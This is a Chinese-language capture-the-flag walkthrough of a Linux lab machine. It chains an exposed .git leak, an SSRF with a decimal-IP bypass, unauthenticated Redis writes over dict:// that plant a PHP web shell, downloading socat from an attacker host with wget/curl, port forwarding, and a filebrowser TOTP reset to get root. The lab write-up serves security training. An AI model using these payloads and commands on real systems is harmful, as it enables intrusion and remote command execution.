靶机：Rd
作者：Radiant (QQ: 1149115353)
靶机ID: 742
系统：Linux
难度：Easy
测试人员：111，Yolo
# user
```
namp -sS 192.168.0.235
```
扫描出来22和80端口开着
登录80端口查看，表面没有任何的信息
dirsearch扫描后发现/.git子目录
登录查看发现项目文件
然后发现config配置中有东西
```
[core]
	repositoryformatversion = 0
	filemode = true
	bare = false
	logallrefupdates = true
[user]
	email = radiant@maze.local
	name = radiant
```
尝试直接ssh连接radiant账户
有密码，连接不上去
查看面板，发现描述中有![[Pasted image 20261116201918.png]]
记得就是没有
直接看日志
发现存在部分zlib文件在`/.git/objects/`中
直接下载解密查看内容
在8e开头的文件中能够看到
![[Pasted image 20261116202435.png]]
有一个叫deploy.sh的文件
那就直接访问/deploy.sh这个文件
`但是其实nuclei能够直接扫描出来`
```
#!/bin/bash
# 閮ㄧ讲杈呭姪鑴氭湰
RADIANT_USER="radiant"
RADIANT_PASS="<redacted>"
echo "[deploy] starting..."
```
能看见一些信息，但是看不见密码
全部文件都解压后发现是在aa为文件头的文件中
![[Pasted image 20261120084605.png]]
密码： Radiant_Maze_2026
尝试ssh连接
ssh连接失败，题解说换一个用户名就行，但是感觉是错的

直接连接尝试一下，但是发现这个服务器的22端口是关闭的，不能通过ssh连接
查看/.git根目录下的index文件
那些提示符看不懂，但是能够看懂有两个文件，deploy.sh和routes.conf
deploy.sh看过了，查看routes.conf
```
# Maze web application - route map (deploy note)
# web app internal routes, keep in sync with apache vhost
#
#   /x7k3m9/  -> link preview service (internal tool)
#   /q2v8p1/  -> admin console
```
两个路由，探测一下然后查看是个什么东西
发现/x7k3m9存在很多的漏洞
![[Pasted image 20261120092549.png]]
可以看见有文件路径遍历，那么就直接`file:///etc/passwd`发现可以直接访问
发现存在ssrf，可以直接访问
在最开始的窗口里面能够看见，已经明确说明了本地开启了redis服务
尝试通过127.0.0.1访问，但是失败了，重新通过2130706433绕过
`http://192.168.0.104/x7k3m9/?url=2130706433`能够直接访问到这个服务的主页面，说明ssrf成功
## Redis攻击
### dict协议
尝试通过`dict://2130706433:6379/info`进行访问
- dict是一个基于 TCP 的事务性查询/响应协议，专门用于从自然语言词典数据库中查询单词定义，常用于渗透测试
- info是redis的info命令，用于获取服务器的各种信息
- 特征是将命令中的空格替换成`:`
注意，dict一般只是用于简单的字符串的传输，不能用于各种复杂的信息传输
这里直接执行info成功了，说明并不需要密码，可以直接进行操作
之后直接利用redis写入payload
```
http://192.168.0.104/x7k3m9/?url=dict://2130706433:6379/config:set:dir:/var/www/html/

http://192.168.0.104/x7k3m9/?url=dict://2130706433:6379/config:set:dbfilename:haha.php
```
- **`CONFIG SET dir /var/www/html`**：这行命令将 Redis 进行 RDB 持久化（即保存数据快照）时的**工作目录**，修改为 Web 服务的根目录。这意味着 Redis 下一次保存数据时，生成的文件会直接落在 Web 目录下。
- **`CONFIG SET dbfilename haha.php`**：这行命令将 RDB 快照的**文件名**修改为 `haha.php`。正常情况下这个文件可能叫 `dump.rdb`，改名后它就变成了一个可以被 Web 服务器解析的 PHP 脚本文件。
```
dict://2130706433:6379/set "<?php system($_GET['cmd']); ?>" x
dict://2130706433:6379/%2573%2565%2574%2520%2522%253c%253f%2570%2568%2570%2520%2573%2579%2573%2574%2565%256d%2528%2524%255f%2547%2545%2554%255b%2527%2563%256d%2564%2527%255d%2529%253b%2520%253f%253e%2522%2520%2578
```
- **`/set "<?php ... ?>" x`**：这是希望 Redis 执行的原始命令：创建一个名为 `x` 的键，值为一段 PHP WebShell 代码。
这个设置键会保存在日志里面，然后就能够直接执行
注意，这个日志文件直接改成了php后缀，所以从`<?php`开始直接可以执行
直接反向连接，注意要全部特殊字符，防止`&`被识别成截断符号
# root
先通过su切换用户成为rediant，就是刚才给我们的用户
```bash
www-data@Maze:/var/www/html$ su radiant
su radiant
Password: Radiant_Maze_2026
```
发现根目录下面有一个hash.txt，爆破出来是dimple，但是没有什么用，不是root密码
`ss -ltnp` 用于列出当前系统上所有**处于监听状态（LISTEN）的 TCP 端口**
使用这个发现存在一个8080端口，不知道是干什么的
```bash
ss -ltnp
State  Recv-Q Send-Q Local Address:Port Peer Address:PortProcess
LISTEN 0      4096       127.0.0.1:8080      0.0.0.0:*          
LISTEN 0      128          0.0.0.0:22        0.0.0.0:*          
LISTEN 0      511        127.0.0.1:6379      0.0.0.0:*          
LISTEN 0      128             [::]:22           [::]:*          
LISTEN 0      511                *:80              *:*
```
想要看一下这个8080的服务，直接转发到9999端口，看一下这个端口是干什么的
```bash
socat TCP-LISTEN:9999,fork,reuseaddr TCP:127.0.0.1:8080 &
```
## 端口转发
### Kali 侧（新开一个终端）

bash

```
cd /share/渗透
python3 -m http.server 8000
```

它会默认绑定 `0.0.0.0`，并打印 `Serving HTTP on 0.0.0.0 port 8000`。

### 靶机侧（就在你那个 pty shell 里）

bash

```
cd /tmp
wget http://192.168.0.139:8000/socat -O socat
chmod +x socat
./socat -V | head -2
```

如果没有 `wget`，就用 `curl`：

bash

```
curl -o socat http://192.168.0.139:8000/socat
```

出现 `socat version 1.7.3.0` 这类输出就说明成功了。

### 校验（可选，但建议按习惯做）

bash

```
# 靶机
md5sum /tmp/socat
# Kali
md5sum /share/渗透/socat
```

两个都应是 `0ba908efef1395288c270c24cdefc31b`。
### 映射
接下来是起映射
```bash
setsid nohup ./socat TCP-LISTEN:9999,fork,reuseaddr TCP:127.0.0.1:8080 >/tmp/s.log 2>&1 &
```
 setsid
- 创建一个**新的会话（session）**，让进程成为该会话的首进程，脱离当前控制终端（controlling terminal）。
- 效果：即使你关闭 SSH 连接 / 终端窗口，进程也不会因为收到 `SIGHUP` 而退出。
- 常常和 `nohup` 一起用，属于"双保险"。
nohup
- "no hang up"：忽略 `SIGHUP` 信号。
- 默认还会把输出重定向到 `nohup.out`，但这里后面又手动重定向了，所以 `nohup.out` 不会产生
./socat
- 执行当前目录下的 `socat` 程序。
- socat 是一个多功能的**双向数据流转发工具**（"SOcket CAT"），常用来做端口转发、协议转换、串口通信等。
TCP-LISTEN:9999,fork,reuseaddr
监听端配置：

| 参数                | 含义                                                                    |
| ----------------- | --------------------------------------------------------------------- |
| `TCP-LISTEN:9999` | 在本机所有网卡的 **9999 端口**上监听 TCP 连接                                        |
| `fork`            | 每来一个连接就 **fork 一个子进程**处理，从而支持**多个并发连接**（不加 fork 只能处理一个连接）             |
| `reuseaddr`       | 设置 `SO_REUSEADDR`，允许端口在 TIME_WAIT 状态下被快速重用，避免"Address already in use" |
TCP:127.0.0.1:8080
- 转发目标：把收到的数据转发到 **本机回环地址 127.0.0.1 的 8080 端口**。
/tmp/s.log 2>&1
- `>` 把 **stdout** 重定向到 `/tmp/s.log`
- `2>&1` 把 **stderr** 也重定向到同一个文件（即 stdout 当前指向的地方）
- 因此 socat 的所有正常/错误输出都会写进 `/tmp/s.log`，方便排查问题。
结尾 `&`
- 把整条命令放到**后台**执行，立即返回 shell 提示符。

之前曾经爆破出来一个密码，出来时dimple
尝试使用登录一下
弹出了双重验证
![[Pasted image 20261122224124.png]]
通过ps aux看一下这个服务是什么东西
```bash
root         399  0.0  3.2 1333924 64544 ?       Ssl  08:49   0:02 /usr/local/bin/fbq -c /etc/filebrowser/config.yaml
```
能够确定这个服务是root运行的
上网搜索这个filebrowser，发现可以通过默认密钥重置密码
测试一下 /api/auth/otp/generate
成功重置密钥
使用标准TOTP算法生成验证码即可
挂载的是整个目录，直接获取root权限
